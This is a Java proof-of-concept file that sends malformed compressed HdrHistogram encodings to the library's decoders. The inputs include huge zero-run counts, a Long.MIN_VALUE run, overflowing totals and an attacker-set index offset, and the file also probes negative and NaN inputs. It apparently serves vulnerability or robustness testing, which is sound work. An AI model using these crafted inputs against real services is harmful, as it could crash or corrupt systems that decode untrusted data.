import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.util.zip.Deflater;
import org.HdrHistogram.Histogram;
import org.HdrHistogram.PackedHistogram;

public class PocJava {
    static void zz(ByteBuffer b, long v) {
        long u = (v << 1) ^ (v >> 63);
        while (true) {
            byte by = (byte)(u & 0x7f);
            u >>>= 7;
            if (u != 0) b.put((byte)(by | 0x80)); else { b.put(by); break; }
        }
    }
    // 9-byte LEB128 for Long.MIN_VALUE zigzag (= all 64 bits set)
    static byte[] minint9() { return new byte[]{(byte)0xff,(byte)0xff,(byte)0xff,(byte)0xff,(byte)0xff,(byte)0xff,(byte)0xff,(byte)0xff,(byte)0xff}; }

    static ByteBuffer wrap(byte[] payload, int normOffset) {
        ByteBuffer enc = ByteBuffer.allocate(40 + payload.length).order(ByteOrder.BIG_ENDIAN);
        enc.putInt(0x1c849313);            // V2 encoding cookie | 0x10
        enc.putInt(payload.length);
        enc.putInt(normOffset);
        enc.putInt(1);                     // sig figs = 1 -> tiny counts array
        enc.putLong(1);                    // lowest
        enc.putLong(1000);                 // highest
        enc.putDouble(1.0);
        enc.put(payload);
        byte[] encBytes = enc.array();
        Deflater d = new Deflater();
        d.setInput(encBytes);
        d.finish();
        byte[] zbuf = new byte[encBytes.length + 1024];
        int zlen = d.deflate(zbuf);
        d.end();
        ByteBuffer out = ByteBuffer.allocate(8 + zlen).order(ByteOrder.BIG_ENDIAN);
        out.putInt(0x1c849314);            // V2 compressed cookie | 0x10
        out.putInt(zlen);
        out.put(zbuf, 0, zlen);
        out.flip();
        return out;
    }

    static byte[] payload(long... vals) {
        ByteBuffer b = ByteBuffer.allocate(16 * vals.length).order(ByteOrder.BIG_ENDIAN);
        for (long v : vals) zz(b, v);
        byte[] p = new byte[b.position()];
        System.arraycopy(b.array(), 0, p, 0, p.length);
        return p;
    }

    static void tryDecode(String name, byte[] payload, int normOffset, boolean packed) {
        System.out.println("--- " + name);
        try {
            ByteBuffer buf = wrap(payload, normOffset);
            if (packed) {
                PackedHistogram h = PackedHistogram.decodeFromCompressedByteBuffer(buf, 0);
                System.out.println("  Packed OK: total=" + h.getTotalCount() + " max=" + h.getMaxValue());
            } else {
                Histogram h = Histogram.decodeFromCompressedByteBuffer(buf, 0);
                System.out.println("  OK: total=" + h.getTotalCount() + " max=" + h.getMaxValue()
                   );
                // try re-encoding (should throw on negative counts)
                try {
                    ByteBuffer re = ByteBuffer.allocate(1 << 20);
                    h.encodeIntoCompressedByteBuffer(re);
                    System.out.println("  re-encode OK");
                } catch (Throwable t) {
                    System.out.println("  re-encode threw: " + t);
                }
            }
        } catch (Throwable t) {
            System.out.println("  THREW: " + t.getClass().getSimpleName() + ": " + t.getMessage());
        }
    }

    public static void main(String[] a) {
        // J1: zero-run far beyond countsArrayLength (~2048 for 1..1000 sig=1), then a count
        tryDecode("J1 dense: zero-run 1,000,000 then +1", concat(payload(-1000000L), payload(1L)), 0, false);
        tryDecode("J1b packed: zero-run 1,000,000 then +1", concat(payload(-1000000L), payload(1L)), 0, true);
        // J2: MinInt64 zero-run (9xFF) then +1
        tryDecode("J2 dense: 9xFF (MinInt64) then +1", concat(minint9(), payload(1L)), 0, false);
        tryDecode("J2b packed: 9xFF then +1", concat(minint9(), payload(1L)), 0, true);
        // J3: total_count overflow: two counts of Long.MAX_VALUE
        tryDecode("J3 dense: count=Long.MAX_VALUE x2 (total wraps)", payload(Long.MAX_VALUE, Long.MAX_VALUE), 0, false);
        // J4: attacker normalizingIndexOffset = 4096 (== ~2x countsLen) with one count
        tryDecode("J4 dense: normOffset=4096, count +1 at index 0", payload(1L), 4096, false);
        // parity probes on a valid histogram
        Histogram h = new Histogram(1, 1000, 1);
        System.out.println("--- parity: empty getMinValue=" + h.getMinValue() + " getMaxValue=" + h.getMaxValue()
            + " p50=" + h.getValueAtPercentile(50) + " NaNpercentile=" + h.getValueAtPercentile(Double.NaN));
        h.recordValue(500);
        System.out.println("--- parity: recorded 500 -> NaNpercentile=" + h.getValueAtPercentile(Double.NaN)
            + " p100=" + h.getValueAtPercentile(100) + " p0=" + h.getValueAtPercentile(0));
        try { h.recordValue(-5); System.out.println("recordValue(-5): accepted"); }
        catch (Throwable t) { System.out.println("recordValue(-5) threw: " + t.getClass().getSimpleName()); }
        try { h.recordValueWithCount(5, -1); System.out.println("recordValueWithCount(5,-1): accepted, total=" + h.getTotalCount()); }
        catch (Throwable t) { System.out.println("recordValueWithCount(5,-1) threw: " + t.getClass().getSimpleName()); }
    }

    static byte[] concat(byte[] x, byte[] y) {
        byte[] r = new byte[x.length + y.length];
        System.arraycopy(x, 0, r, 0, x.length);
        System.arraycopy(y, 0, r, x.length, y.length);
        return r;
    }
}
